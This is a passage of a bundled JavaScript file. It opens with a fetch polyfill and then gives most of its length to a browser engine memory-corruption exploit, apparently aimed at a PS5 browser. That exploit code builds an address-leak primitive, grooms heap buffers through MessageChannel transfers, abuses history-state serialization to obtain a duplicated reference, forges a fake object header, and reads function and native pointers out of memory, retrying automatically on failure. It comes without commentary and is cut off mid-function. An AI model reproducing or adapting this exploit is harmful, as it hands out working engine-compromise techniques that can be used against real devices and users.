      if (request.credentials === "include") {
        xhr.withCredentials = true;
      } else if (request.credentials === "omit") {
        xhr.withCredentials = false;
      }
      if ("responseType" in xhr) {
        if (support.blob) {
          xhr.responseType = "blob";
        } else if (support.arrayBuffer) {
          xhr.responseType = "arraybuffer";
        }
      }
      if (init && _typeof(init.headers) === "object" && !(init.headers instanceof Headers || g.Headers && init.headers instanceof g.Headers)) {
        var names = [];
        Object.getOwnPropertyNames(init.headers).forEach(function (name) {
          names.push(normalizeName(name));
          xhr.setRequestHeader(name, normalizeValue(init.headers[name]));
        });
        request.headers.forEach(function (value, name) {
          if (names.indexOf(name) === -1) {
            xhr.setRequestHeader(name, value);
          }
        });
      } else {
        request.headers.forEach(function (value, name) {
          xhr.setRequestHeader(name, value);
        });
      }
      if (request.signal) {
        request.signal.addEventListener("abort", abortXhr);
        xhr.onreadystatechange = function () {
          if (xhr.readyState === 4) {
            request.signal.removeEventListener("abort", abortXhr);
          }
        };
      }
      xhr.send(typeof request._bodyInit === "undefined" ? null : request._bodyInit);
    });
  }
  var g, support, viewClasses, isArrayBufferView, methods, redirectStatuses, DOMException;
  var init_fetch = __esm({
    "node_modules/whatwg-fetch/fetch.js": function node_modules_whatwgFetch_fetchJs() {
      g = typeof globalThis !== "undefined" && globalThis || typeof self !== "undefined" && self || typeof global !== "undefined" && global || {};
      support = {
        searchParams: "URLSearchParams" in g,
        iterable: "Symbol" in g && "iterator" in Symbol,
        blob: "FileReader" in g && "Blob" in g && function () {
          try {
            new Blob();
            return true;
          } catch (e) {
            return false;
          }
        }(),
        formData: "FormData" in g,
        arrayBuffer: "ArrayBuffer" in g
      };
      if (support.arrayBuffer) {
        viewClasses = ["[object Int8Array]", "[object Uint8Array]", "[object Uint8ClampedArray]", "[object Int16Array]", "[object Uint16Array]", "[object Int32Array]", "[object Uint32Array]", "[object Float32Array]", "[object Float64Array]"];
        isArrayBufferView = ArrayBuffer.isView || function (obj) {
          return obj && viewClasses.indexOf(Object.prototype.toString.call(obj)) > -1;
        };
      }
      Headers.prototype.append = function (name, value) {
        name = normalizeName(name);
        value = normalizeValue(value);
        var oldValue = this.map[name];
        this.map[name] = oldValue ? oldValue + ", " + value : value;
      };
      Headers.prototype["delete"] = function (name) {
        delete this.map[normalizeName(name)];
      };
      Headers.prototype.get = function (name) {
        name = normalizeName(name);
        return this.has(name) ? this.map[name] : null;
      };
      Headers.prototype.has = function (name) {
        return this.map.hasOwnProperty(normalizeName(name));
      };
      Headers.prototype.set = function (name, value) {
        this.map[normalizeName(name)] = normalizeValue(value);
      };
      Headers.prototype.forEach = function (callback, thisArg) {
        for (var name in this.map) {
          if (this.map.hasOwnProperty(name)) {
            callback.call(thisArg, this.map[name], name, this);
          }
        }
      };
      Headers.prototype.keys = function () {
        var items = [];
        this.forEach(function (value, name) {
          items.push(name);
        });
        return iteratorFor(items);
      };
      Headers.prototype.values = function () {
        var items = [];
        this.forEach(function (value) {
          items.push(value);
        });
        return iteratorFor(items);
      };
      Headers.prototype.entries = function () {
        var items = [];
        this.forEach(function (value, name) {
          items.push([name, value]);
        });
        return iteratorFor(items);
      };
      if (support.iterable) {
        Headers.prototype[Symbol.iterator] = Headers.prototype.entries;
      }
      methods = ["CONNECT", "DELETE", "GET", "HEAD", "OPTIONS", "PATCH", "POST", "PUT", "TRACE"];
      Request.prototype.clone = function () {
        return new Request(this, {
          body: this._bodyInit
        });
      };
      Body.call(Request.prototype);
      Body.call(Response.prototype);
      Response.prototype.clone = function () {
        return new Response(this._bodyInit, {
          status: this.status,
          statusText: this.statusText,
          headers: new Headers(this.headers),
          url: this.url
        });
      };
      Response.error = function () {
        var response = new Response(null, {
          status: 200,
          statusText: ""
        });
        response.ok = false;
        response.status = 0;
        response.type = "error";
        return response;
      };
      redirectStatuses = [301, 302, 303, 307, 308];
      Response.redirect = function (url, status) {
        if (redirectStatuses.indexOf(status) === -1) {
          throw new RangeError("Invalid status code");
        }
        return new Response(null, {
          status: status,
          headers: {
            location: url
          }
        });
      };
      DOMException = g.DOMException;
      try {
        new DOMException();
      } catch (err) {
        DOMException = function DOMException(message, name) {
          this.message = message;
          this.name = name;
          var error = Error(message);
          this.stack = error.stack;
        };
        DOMException.prototype = Object.create(Error.prototype);
        DOMException.prototype.constructor = DOMException;
      }
      fetch2.polyfill = true;
      if (!g.fetch) {
        g.fetch = fetch2;
        g.Headers = Headers;
        g.Request = Request;
        g.Response = Response;
      }
    }
  });
  function resetProfile() {
    profile.carrierSID = UNSEEN;
    profile.carrierType = UNSEEN;
    profile.carrierFlags = UNSEEN;
    profile.carrierMode = UNSEEN;
    profile.carrierByte28 = UNSEEN;
    profile.holderSID = UNSEEN;
    profile.holderType = UNSEEN;
    profile.holderFlags = UNSEEN;
    profile.functionSID = UNSEEN;
    profile.functionType = UNSEEN;
    profile.functionFlags = UNSEEN;
    profile.nativeExecSID = UNSEEN;
    profile.nativeExecType = UNSEEN;
    profile.nativeExecFlags = UNSEEN;
  }
  function hex(value) {
    return "0x".concat(value.toString(16));
  }
  function buffer(size) {
    return new ArrayBuffer(size);
  }
  function allZero(bytes, start, end) {
    for (var i = start; i < end; ++i) {
      if (bytes[i] !== 0) return false;
    }
    return true;
  }
  function uint32At(bytes, offset) {
    return bytes[offset] + bytes[offset + 1] * 256 + bytes[offset + 2] * 65536 + bytes[offset + 3] * 16777216;
  }
  function low48At(bytes, offset) {
    return bytes[offset] + bytes[offset + 1] * 256 + bytes[offset + 2] * 65536 + bytes[offset + 3] * 16777216 + bytes[offset + 4] * 4294967296 + bytes[offset + 5] * 1099511627776;
  }
  function readBytes(destination, source, count) {
    for (var i = 0; i < count; ++i) destination[i] = source[i];
  }
  function sameBytes(left, right, count) {
    for (var i = 0; i < count; ++i) {
      if (left[i] !== right[i]) return false;
    }
    return true;
  }
  function readTwiceMatches(destination, source, count) {
    readBytes(destination, source, count);
    return sameBytes(destination, source, count);
  }
  function aimCarrier(candidate, address) {
    var high = Math.floor(address / 4294967296);
    scratchWords[0] = address - high * 4294967296;
    scratchWords[1] = high;
    for (var i = 0; i < 8; ++i) candidate[16 + i] = scratchBytes[i];
  }
  function restoreCarrier(candidate) {
    for (var i = 0; i < 8; ++i) candidate[16 + i] = rwHeader[16 + i];
  }
  function pointerFromWords(words, offset) {
    if (words[offset + 3] !== 0) return NaN;
    return words[offset] + words[offset + 1] * 65536 + words[offset + 2] * 4294967296;
  }
  function plausibleCell(value) {
    return value > 4294967296 && value <= 281474976710655 && value <= 9007199254740991 && Math.floor(value) === value && value % 8 === 0;
  }
  function plausibleAddress(value) {
    return value > 4294967296 && value <= 281474976710655 && value <= 9007199254740991 && Math.floor(value) === value;
  }
  function canonicalLow48(bytes, offset) {
    return bytes[offset + 6] === 0 && bytes[offset + 7] === 0;
  }
  function dumpHex(bytes, count) {
    var out = "";
    for (var i = 0; i < count; ++i) out += bytes[i].toString(16).padStart(2, "0");
    return out;
  }
  function encodedHeaderNumber() {
    var raw = new ArrayBuffer(8);
    var u32 = new Uint32Array(raw);
    var f64 = new Float64Array(raw);
    u32[0] = 16976;
    u32[1] = 17180672;
    return f64[0];
  }
  function emit(tag, detail) {
    if (onEvent === null) return;
    try {
      onEvent(tag, detail === void 0 ? "" : String(detail), attemptNumber);
    } catch (_unused) {}
  }
  function checkCarrierIdentity(candidate) {
    if (!plausibleAddress(rwOriginalVector) || rwOriginalVector % 8 !== 0 || IDENT_OFFSET + 8 > RW_BUFFER_SIZE) return 0;
    aimCarrier(candidate, rwOriginalVector + IDENT_OFFSET);
    readBytes(identityBytes, rwView, 8);
    restoreCarrier(candidate);
    return sameBytes(identityBytes, identityMagic, 8) && rwView[0] === 60 ? 1 : -1;
  }
  function runIdentityProof(candidate) {
    candidateMutationStarted = true;
    identityResult = checkCarrierIdentity(candidate);
    return identityResult === 1;
  }
  function ceilingReached() {
    return attemptCeiling > 0 && attemptNumber >= attemptCeiling;
  }
  function giveUp(reason) {
    stopped = true;
    emit("CORE-GIVE-UP", "reason=".concat(reason, "-attempts=").concat(attemptNumber));
    var reject = settleReject;
    settleResolve = null;
    settleReject = null;
    running = false;
    if (reject !== null) reject(new Error("core: gave up after ".concat(attemptNumber, " attempts (").concat(reason, ")")));
  }
  function failed() {
    if (ceilingReached()) {
      giveUp("attempt-ceiling");
      return;
    }
    emit("AUTO-RETRY-AFTER-FAILURE", "attempt=".concat(attemptNumber));
    stopped = false;
    retryScheduled = false;
    setTimeout(function () {
      try {
        history.replaceState(null, "");
      } catch (_unused2) {}
      attemptNumber++;
      startAttempt();
    }, AUTO_RETRY_DELAY_MS);
  }
  function releaseAttemptAllocations() {
    referenceTarget = null;
    rwBuffer = null;
    rwView = null;
    rwMirror = null;
    targetBuffer = null;
    targetView = null;
    fakeHost = null;
    lengthWord = null;
    anchorElement = null;
    markerObjectA = null;
    markerObjectB = null;
    targetHolder = null;
    holderGuardA = null;
    holderGuardB = null;
    fillerGraph = null;
    outerGraph = null;
    leakedScope = null;
    getterCarrier = null;
    preparedSymbolObject = null;
    capturedString = null;
    capturedWords = null;
    predecessorWords = null;
    keepAlive = null;
    try {
      history.replaceState(null, "");
    } catch (_unused3) {}
    if (typeof globalThis.gc === "function") {
      try {
        globalThis.gc();
      } catch (_unused4) {}
    }
  }
  function scheduleSafeRetry(reason) {
    if (retryScheduled || stopped) return;
    var candidateStateSafe = !candidateEverReturned || zeroHeaderMiss && !candidateMutationStarted;
    if (!retrySafe || !candidateStateSafe || candidateMutationStarted || !attemptPersisted) {
      emit("AUTO-RETRY-NOT-SCHEDULED", "reason=".concat(reason, "-safe=").concat(retrySafe, "-candidate-seen=").concat(candidateEverReturned, "-candidate-mutated=").concat(candidateMutationStarted, "-candidate-state-safe=").concat(candidateStateSafe, "-attempt-persisted=").concat(attemptPersisted));
      failed();
      return;
    }
    if (ceilingReached()) {
      giveUp("attempt-ceiling");
      return;
    }
    retryScheduled = true;
    var nextAttempt = attemptNumber + 1;
    emit("AUTO-RETRY-SCHEDULED", "reason=".concat(reason, "-next-attempt=").concat(nextAttempt));
    releaseAttemptAllocations();
    setTimeout(function () {
      var candidateStillSafe = !candidateEverReturned || zeroHeaderMiss && !candidateMutationStarted;
      if (!retrySafe || !candidateStillSafe || candidateMutationStarted || stopped) {
        emit("AUTO-RETRY-CANCELLED", "reason=".concat(reason, "-retry-safe=").concat(retrySafe, "-candidate-safe=").concat(candidateStillSafe, "-candidate-mutated=").concat(candidateMutationStarted));
        failed();
        return;
      }
      attemptNumber = nextAttempt;
      startAttempt();
    }, Math.max(AUTO_RETRY_DELAY_MS, 750));
  }
  function finishEarlySafeAttempt(tag, extra, reason) {
    retrySafe = true;
    emit(tag, "".concat(extra, "-retry-safe=true-candidate-seen=false-candidate-mutated=false"));
    scheduleSafeRetry(reason);
  }
  function resetAttemptState() {
    referenceTarget = null;
    rwBuffer = null;
    rwView = null;
    rwMirror = null;
    targetBuffer = null;
    targetView = null;
    fakeHost = null;
    lengthWord = null;
    anchorElement = null;
    markerObjectA = null;
    markerObjectB = null;
    targetHolder = null;
    holderGuardA = null;
    holderGuardB = null;
    fillerGraph = null;
    outerGraph = null;
    leakedScope = null;
    getterCarrier = null;
    preparedSymbolObject = null;
    capturedString = null;
    capturedWords = null;
    copiedLength = 0;
    captureState = 0;
    captureError = null;
    hostAddress = NaN;
    fakeAddress = NaN;
    predecessorWords = null;
    keepAlive = new Array(DRAIN_COUNT + 3);
    keepIndex = 0;
    pointerLow = 0;
    pointerHigh = 0;
    targetAddress = NaN;
    targetAddressLow = 0;
    targetAddressHigh = 0;
    nativeTargetAddress = NaN;
    anchorElementAddress = NaN;
    markerAAddress = NaN;
    markerBAddress = NaN;
    rwOriginalVector = NaN;
    rwHeaderOK = false;
    holderHeaderOK = false;
    functionHeaderOK = false;
    nativeExecutableHeaderOK = false;
    functionStructureID = 0;
    nativeExecutableStructureID = 0;
    executableAddress = NaN;
    nativeFunctionAddress = NaN;
    nativeConstructorAddress = NaN;
    pointersRepeated = false;
    restoreObserved = false;
    retrySafe = false;
    retryScheduled = false;
    candidateEverReturned = false;
    candidateMutationStarted = false;
    zeroHeaderMiss = false;
    identityResult = 0;
    identityBytes.fill(0);
    compositionState = 0;
    compositionLength = 0;
    compositionError = null;
    liveCandidate = null;
    resetProfile();
    rwHeader.fill(0);
    targetHeader.fill(0);
    holderHeader.fill(0);
  }
  function startAttempt() {
    if (fakeReleased) return;
    if (stopped) return;
    resetAttemptState();
    try {
      sessionStorage.setItem(attemptKey, String(attemptNumber));
      attemptPersisted = sessionStorage.getItem(attemptKey) === String(attemptNumber);
    } catch (_unused5) {}
    emit("ATTEMPT-START", "attempt-persisted=".concat(attemptPersisted, "-capture-ms=").concat(CAPTURE_DELAY_MS, "-compose-ms=").concat(COMPOSE_DELAY_MS));
    try {
      buildAndStoreGraph();
      for (var i = 0; i < 8; ++i) rwView[IDENT_OFFSET + i] = identityMagic[i];
      prepareAddrof();
    } catch (error) {
      finishEarlySafeAttempt("SETUP-THREW", "".concat(error === null || error === void 0 ? void 0 : error.name, ":").concat(String(error === null || error === void 0 ? void 0 : error.message).slice(0, 80)), "setup-threw");
    }
  }
  function leakScopeObject() {
    var Leaker = function () {
      function Leaker() {
        _classCallCheck(this, Leaker);
      }
      return _createClass(Leaker, [{
        key: "leak",
        value: function leak() {
          return _superPropGet(Leaker, "foo", this, 1);
        }
      }]);
    }();
    Leaker.prototype.__proto__ = new Proxy({}, {
      get: function get(target, property, receiver) {
        return receiver;
      }
    });
    var leak = Leaker.prototype.leak;
    return function () {
      return leak();
    }();
  }
  function prepareSymbolWrapper(F) {
    leakedScope = leakScopeObject();
    if (leakedScope === void 0 || leakedScope === null) throw new Error("scope-not-leaked");
    for (var i = 0; i < 512; i++) leakedScope["p".concat(i)] = i;
    for (var j = 0; j < 8; j++) leakedScope[j] = 1.1 * j;
    Object.defineProperty(leakedScope, "g", {
      get: F,
      configurable: true
    });
    return Object(leakedScope.g);
  }
  function buildFakeHost() {
    rwBuffer = new ArrayBuffer(RW_BUFFER_SIZE);
    rwView = new Uint8Array(rwBuffer);
    rwMirror = new Uint8Array(rwBuffer);
    rwMirror[0] = 60;
    targetBuffer = new ArrayBuffer(32);
    targetView = new Uint8Array(targetBuffer);
    targetView[0] = 165;
    lengthWord = {
      keep: 1364283729
    };
    fakeHost = {
      q0: encodedHeaderNumber(),
      q1: 1.1,
      q2: rwView,
      q3: lengthWord,
      q4: 2.2,
      q5: 3.3
    };
    delete fakeHost.q1;
    delete fakeHost.q4;
    delete fakeHost.q5;
    if (!Number.isFinite(fakeHost.q0) || fakeHost.q2 !== rwView || fakeHost.q3 !== lengthWord || rwView[0] !== 60 || targetView[0] !== 165 || typeof nativeTarget !== "function") throw new Error("fake-host-shape-failed");
    anchorElement = document.createElement("textarea");
    markerObjectA = {
      marker: 1296126539,
      kind: "probe-marker-a"
    };
    markerObjectB = {
      marker: 1296126540,
      kind: "probe-marker-b"
    };
    holderGuardA = {
      marker: 1213156420
    };
    holderGuardB = {
      marker: 1196769618
    };
    targetHolder = {
      q0: nativeTarget,
      q1: anchorElement,
      q2: markerObjectA,
      q3: markerObjectB,
      q4: holderGuardA,
      q5: holderGuardB
    };
    if (targetHolder.q0 !== nativeTarget || targetHolder.q1 !== anchorElement || targetHolder.q2 !== markerObjectA || targetHolder.q3 !== markerObjectB || targetHolder.q4 !== holderGuardA || targetHolder.q5 !== holderGuardB || anchorElement === null || _typeof(anchorElement) !== "object" || markerObjectA.marker !== 1296126539 || markerObjectB.marker !== 1296126540) throw new Error("probe-holder-shape-failed");
  }
  function buildAndStoreGraph() {
    referenceTarget = {
      marker: 1364283729,
      kind: "serialized-reference"
    };
    buildFakeHost();
    emit("SSV-BUILD", "k=".concat(K, "-n=").concat(DRAIN_COUNT));
    fillerGraph = new Array(65533);
    var pos = 0;
    var huge = BigInt("1") << BigInt("40");
    for (var b = 0; b < FILLER_BIGINTS; ++b) fillerGraph[pos++] = huge + BigInt(b);
    for (var o = 0; o < FILLER_OBJECTS; ++o) fillerGraph[pos++] = {};
    outerGraph = new Array(CONTROL_INDEX + 1);
    outerGraph[0] = fillerGraph;
    outerGraph[1] = referenceTarget;
    outerGraph[2] = referenceTarget;
    outerGraph[CONTROL_INDEX] = CONTROL_INT;
    emit("SSV-BUILT", "duplicate-index=".concat(DUPLICATE_INDEX));
    emit("SSV-STORE-ENTER", "writer-ref=0x".concat((65536 - K).toString(16)));
    history.replaceState(outerGraph, "");
    emit("SSV-STORED", "fake-host-and-probe-holder-not-serialized");
  }
  function prepareAddrof() {
    capturedWords = new Uint16Array(16);
    getterCarrier = function getterCarrierFunction() {
      return 7;
    };
    emit("ADDROF-PREP-BEGIN", "slots=".concat(CARRIER_SLOTS, "-bytes=").concat(CARRIER_BYTES));
    getterCarrier[0] = fakeHost;
    for (var i = 1; i < CARRIER_SLOTS; i++) getterCarrier[i] = 0;
    getterCarrier[1] = targetHolder;
    getterCarrier[2] = fakeHost;
    getterCarrier[3] = targetHolder;
    emit("ADDROF-CARRIER-DONE", "host-holder-host-holder");
    preparedSymbolObject = prepareSymbolWrapper(getterCarrier);
    emit("ADDROF-WRAPPER-READY", "wait=".concat(CAPTURE_DELAY_MS, "ms"));
    setTimeout(runAddrofCapture, CAPTURE_DELAY_MS);
    setTimeout(beginComposition, COMPOSE_DELAY_MS);
  }
  function runAddrofCapture() {
    try {
      capturedString = symbolToString.call(preparedSymbolObject);
      copiedLength = capturedString.length;
      for (var i = 0; i < 16; i++) capturedWords[i] = capturedString.charCodeAt(7 + i);
      capturedString = null;
      captureState = 1;
    } catch (error) {
      captureError = error;
      captureState = -1;
    }
  }
  function fillRawCellPointers(backing, pointer) {
    pointerHigh = Math.floor(pointer / 4294967296);
    pointerLow = pointer - pointerHigh * 4294967296;
    if (!plausibleCell(pointer) || pointerHigh < 0 || pointerHigh > 65535 || Math.floor(pointerLow) !== pointerLow || pointerLow < 0 || pointerLow > 4294967295 || pointerLow + pointerHigh * 4294967296 !== pointer) throw new Error("invalid-low48-fake-address");
    predecessorWords = new Uint32Array(backing);
    for (var i = 0; i < predecessorWords.length; i += 2) {
      predecessorWords[i] = pointerLow;
      predecessorWords[i + 1] = pointerHigh;
    }
    var last = predecessorWords.length - 2;
    if (predecessorWords[0] !== pointerLow || predecessorWords[1] !== pointerHigh || predecessorWords[last] !== pointerLow || predecessorWords[last + 1] !== pointerHigh) throw new Error("pointer-fill-verification-failed");
  }
  function clearPredecessor() {
    if (predecessorWords !== null) predecessorWords.fill(0);
  }
  function loadHistoryCritical() {
    var result = null;
    var candidate = null;
    var rwHeaderCaptured = false;
    var rwVectorTouched = false;
    try {
      result = history.state;
      compositionLength = result.length;
      if (compositionLength !== EXPECTED_LENGTH) {
        result[DUPLICATE_INDEX] = void 0;
        result = null;
        clearPredecessor();
        retrySafe = true;
        compositionState = 3;
        return;
      }
      if (result[1] === result[DUPLICATE_INDEX]) {
        result[DUPLICATE_INDEX] = void 0;
        candidate = null;
        result = null;
        clearPredecessor();
        retrySafe = true;
        compositionState = 2;
        return;
      }
      candidate = result[DUPLICATE_INDEX];
      candidateEverReturned = true;
      result[DUPLICATE_INDEX] = void 0;
      result = null;
      readBytes(rwHeader, candidate, CELL_BYTES);
      rwHeaderCaptured = true;
      var rwSID = uint32At(rwHeader, 0);
      var rwButterfly = low48At(rwHeader, 8);
      var rwLength = uint32At(rwHeader, 24);
      rwOriginalVector = low48At(rwHeader, 16);
      var rwTailByte = rwHeader[32];
      var rwOffsetZero = allZero(rwHeader, 33, 40) && (rwTailByte === 0 || rwTailByte === 2);
      profile.carrierSID = rwSID;
      profile.carrierType = rwHeader[5];
      profile.carrierFlags = rwHeader[6];
      profile.carrierMode = rwHeader[28];
      profile.carrierByte28 = rwHeader[40];
      profile.carrierByte20 = rwHeader[32];
      rwHeaderOK = rwSID >= 256 && rwSID < 134217728 && rwHeader[4] === 0 && (rwHeader[7] === 0 || rwHeader[7] === 1) && rwHeader[14] === 0 && rwHeader[15] === 0 && rwButterfly > 4294967296 && rwButterfly % 8 === 0 && rwHeader[22] === 0 && rwHeader[23] === 0 && rwOriginalVector > 4294967296 && rwOriginalVector % 8 === 0 && rwLength === RW_BUFFER_SIZE && rwHeader[29] === 0 && rwHeader[30] === 0 && rwHeader[31] === 0 && rwOffsetZero;
      if (!rwHeaderOK) {
        zeroHeaderMiss = allZero(rwHeader, 0, CELL_BYTES);
        retrySafe = zeroHeaderMiss && !rwVectorTouched && !candidateMutationStarted;
        candidate = null;
        clearPredecessor();
        compositionState = 3;
        return;
      }
      rwVectorTouched = true;
      var identityProved = runIdentityProof(candidate);
      rwVectorTouched = false;
      if (!identityProved) {
        candidate = null;
        clearPredecessor();
        compositionState = 3;
        return;
      }
      for (var i = 0; i < 8; ++i) scratchBytes[i] = rwHeader[i];
      if (scratchBytes[6] >= 2) {
        scratchBytes[6] -= 2;
      } else {
        scratchBytes[6] = scratchBytes[6] + 256 - 2 & 255;
        scratchBytes[7] = scratchBytes[7] - 1 & 255;
      }
      var upgradedHeader = scratchDouble[0];
      var upgradedFinite = upgradedHeader === upgradedHeader && upgradedHeader !== Infinity && upgradedHeader !== -Infinity;
      if (!upgradedFinite) {
        candidate = null;
        clearPredecessor();
        compositionState = 3;
        return;
      }
      candidateMutationStarted = true;
      fakeHost.q0 = upgradedHeader;
      if (fakeHost.q0 !== upgradedHeader) {
        candidate = null;
        clearPredecessor();
        compositionState = 3;
        return;
      }
      rwVectorTouched = true;
      aimCarrier(candidate, targetAddress);
      var holderRepeated = readTwiceMatches(holderHeader, rwView, HOLDER_BYTES);
      var holderSID = uint32At(holderHeader, 0);
      var holderButterflyZero = allZero(holderHeader, 8, 16);
      nativeTargetAddress = low48At(holderHeader, 16);
      anchorElementAddress = low48At(holderHeader, 24);
      markerAAddress = low48At(holderHeader, 32);
      markerBAddress = low48At(holderHeader, 40);
      var holderGuardAAddress = low48At(holderHeader, 48);
      var holderGuardBAddress = low48At(holderHeader, 56);
      profile.holderSID = holderSID;
      profile.holderType = holderHeader[5];
      profile.holderFlags = holderHeader[6];
      holderHeaderOK = holderRepeated && holderSID >= 256 && holderSID < 134217728 && targetAddress % 16 === 0 && holderHeader[4] === 0 && (holderHeader[7] === 0 || holderHeader[7] === 1) && holderButterflyZero && plausibleCell(nativeTargetAddress) && plausibleCell(anchorElementAddress) && plausibleCell(markerAAddress) && plausibleCell(markerBAddress) && plausibleCell(holderGuardAAddress) && plausibleCell(holderGuardBAddress) && canonicalLow48(holderHeader, 16) && canonicalLow48(holderHeader, 24) && canonicalLow48(holderHeader, 32) && canonicalLow48(holderHeader, 40) && canonicalLow48(holderHeader, 48) && canonicalLow48(holderHeader, 56) && nativeTargetAddress !== anchorElementAddress && nativeTargetAddress !== markerAAddress && anchorElementAddress !== markerAAddress && markerAAddress !== markerBAddress && holderGuardAAddress !== holderGuardBAddress;
      if (!holderHeaderOK) {
        restoreCarrier(candidate);
        rwVectorTouched = false;
        candidate = null;
        clearPredecessor();
        compositionState = 3;
        return;
      }
      aimCarrier(candidate, nativeTargetAddress);
      readBytes(targetHeader, rwView, FUNCTION_BYTES);
      functionStructureID = uint32At(targetHeader, 0);
      var functionButterfly = low48At(targetHeader, 8);
      var functionScope = low48At(targetHeader, 16);
      executableAddress = low48At(targetHeader, 24);
      profile.functionSID = functionStructureID;
      profile.functionType = targetHeader[5];
      profile.functionFlags = targetHeader[6];
      var functionType1 = targetHeader[5];
      functionHeaderOK = functionStructureID >= 256 && functionStructureID < 134217728 && nativeTargetAddress % 16 === 0 && targetHeader[4] === 0 && (targetHeader[7] === 0 || targetHeader[7] === 1) && targetHeader[14] === 0 && targetHeader[15] === 0 && targetHeader[22] === 0 && targetHeader[23] === 0 && targetHeader[30] === 0 && targetHeader[31] === 0 && functionButterfly > 4294967296 && functionButterfly <= 281474976710655 && functionButterfly % 8 === 0 && functionScope > 4294967296 && functionScope <= 281474976710655 && functionScope % 8 === 0 && executableAddress > 4294967296 && executableAddress <= 281474976710655 && executableAddress % 16 === 0 && (executableAddress & 1) === 0;
      if (!functionHeaderOK) {
        restoreCarrier(candidate);
        rwVectorTouched = false;
        candidate = null;
        clearPredecessor();
        compositionState = 3;
        return;
      }
      aimCarrier(candidate, executableAddress);
      readBytes(targetHeader, rwView, NATIVE_EXECUTABLE_BYTES);
      nativeExecutableStructureID = uint32At(targetHeader, 0);
      nativeFunctionAddress = low48At(targetHeader, 40);
      nativeConstructorAddress = low48At(targetHeader, 48);
      profile.nativeExecSID = nativeExecutableStructureID;
      profile.nativeExecType = targetHeader[5];
      profile.nativeExecFlags = targetHeader[6];
      try {
        globalThis.__ps5NativeCtor = nativeConstructorAddress;
      } catch (e) {}
      var nativeExecType1 = targetHeader[5];
      nativeExecutableHeaderOK = nativeExecutableStructureID >= 256 && nativeExecutableStructureID < 134217728 && targetHeader[4] === 0 && (targetHeader[7] === 0 || targetHeader[7] === 1) && targetHeader[46] === 0 && targetHeader[47] === 0 && targetHeader[54] === 0 && targetHeader[55] === 0 && plausibleAddress(nativeFunctionAddress) && plausibleAddress(nativeConstructorAddress) && canonicalLow48(targetHeader, 40) && canonicalLow48(targetHeader, 48) && nativeFunctionAddress !== nativeConstructorAddress;
      if (!nativeExecutableHeaderOK) {
        restoreCarrier(candidate);
        rwVectorTouched = false;
        candidate = null;
        clearPredecessor();
        compositionState = 3;
        return;
      }
      aimCarrier(candidate, nativeTargetAddress);
      var executableAddress2 = low48At(rwView, 24);
      var functionType2 = rwView[5];
      aimCarrier(candidate, executableAddress);
      var nativeFunctionAddress2 = low48At(rwView, 40);
      var nativeConstructorAddress2 = low48At(rwView, 48);
      var nativeExecutableType2 = rwView[5];
      pointersRepeated = executableAddress2 === executableAddress && nativeFunctionAddress2 === nativeFunctionAddress && nativeConstructorAddress2 === nativeConstructorAddress && functionType2 === functionType1 && nativeExecutableType2 === nativeExecType1;
      restoreCarrier(candidate);
      rwVectorTouched = false;
      targetView[0] = 165;
      rwMirror[0] = 60;
      restoreObserved = rwView[0] === 60 && rwMirror[0] === 60 && targetView[0] === 165;
      liveCandidate = candidate;
      candidate = null;
      clearPredecessor();
      compositionState = 1;
    } catch (error) {
      retrySafe = candidate === null && result === null && !rwHeaderCaptured && (error === null || error === void 0 ? void 0 : error.name) === "TypeError";
      if (result !== null) {
        try {
          result[DUPLICATE_INDEX] = void 0;
        } catch (_unused6) {}
      }
      if (candidate !== null && rwHeaderCaptured && rwVectorTouched) {
        try {
          restoreCarrier(candidate);
        } catch (_unused7) {}
      }
      candidate = null;
      result = null;
      try {
        targetView[0] = 165;
      } catch (_unused8) {}
      try {
        rwMirror[0] = 60;
      } catch (_unused9) {}
      try {
        clearPredecessor();
      } catch (_unused0) {}
      compositionError = error;
      compositionState = -1;
    }
  }
  function runGroomAndLoad() {
    try {
      emit("SSV-GROOM-ENTER", "n=".concat(DRAIN_COUNT));
      var channel = new MessageChannel();
      channel.port1.close();
      channel.port2.close();
      for (var i = 0; i < DRAIN_COUNT; ++i) keepAlive[keepIndex++] = buffer(DRAIN_SIZE);
      var slab = buffer(SLAB_SIZE);
      channel.port1.postMessage(0, [slab]);
      slab = null;
      var butterflyHole1 = buffer(BUTTERFLY_HOLE_SIZE);
      var butterflyHole2 = buffer(BUTTERFLY_HOLE_SIZE);
      var separator = buffer(SEPARATOR_SIZE);
      var earlyHole = buffer(EARLY_HOLE_SIZE);
      var guard = buffer(GUARD_SIZE);
      var predecessor = buffer(PREDECESSOR_SIZE);
      var finalHole = buffer(FINAL_HOLE_SIZE);
      fillRawCellPointers(predecessor, fakeAddress);
      keepAlive[keepIndex++] = separator;
      keepAlive[keepIndex++] = guard;
      keepAlive[keepIndex++] = predecessor;
      emit("PREDECESSOR-FILLED", "qwords=".concat(PREDECESSOR_SIZE / 8, "-fake=").concat(hex(fakeAddress)));
      criticalBarrier(fakeAddress, targetAddress);
      channel.port1.postMessage(0, [butterflyHole1, butterflyHole2, earlyHole, finalHole]);
      loadHistoryCritical();
      outerGraph = null;
      fillerGraph = null;
      try {
        history.replaceState(null, "");
      } catch (e) {}
    } catch (error) {
      try {
        clearPredecessor();
      } catch (_unused1) {}
      retrySafe = true;
      compositionError = error;
      compositionState = -1;
    }
    reportComposition();
  }
  function ensureBarrierNode() {
    if (barrierNode !== null) return;
    try {
      barrierNode = document.createElement("div");
      barrierNode.style.cssText = "position:absolute;left:-9999px;top:0";
      document.body.appendChild(barrierNode);
    } catch (_unused10) {
      barrierNode = null;
    }
  }
  function defaultCriticalBarrier(fake, target) {
    try {
      var line = "CRITICAL-LOAD-NEXT-fake=".concat(hex(fake), "-target=").concat(hex(target));
      if (barrierNode !== null) {
        barrierNode.textContent = line;
        void barrierNode.offsetWidth;
      }
      void new Blob([line], {
        type: "text/plain"
      });
      try {
        sessionStorage.setItem(burstKey, line);
      } catch (_unused11) {}
    } catch (_unused12) {}
  }
  function beginComposition() {
    if (captureState === 0) {
      finishEarlySafeAttempt("ADDROF-NO-RESULT", "capture-task-did-not-finish", "addrof-no-result");
      return;
    }
    if (captureState < 0) {
      finishEarlySafeAttempt("ADDROF-THREW", "".concat(captureError === null || captureError === void 0 ? void 0 : captureError.name, ":") + String(captureError === null || captureError === void 0 ? void 0 : captureError.message).slice(0, 80), "addrof-threw");
      return;
    }
    var a0 = pointerFromWords(capturedWords, 0);
    var b0 = pointerFromWords(capturedWords, 4);
    var a1 = pointerFromWords(capturedWords, 8);
    var b1 = pointerFromWords(capturedWords, 12);
    var repeated = a0 === a1 && b0 === b1;
    var distinct = a0 !== b0;
    var plausible = plausibleCell(a0) && plausibleCell(b0) && plausibleCell(a1) && plausibleCell(b1);
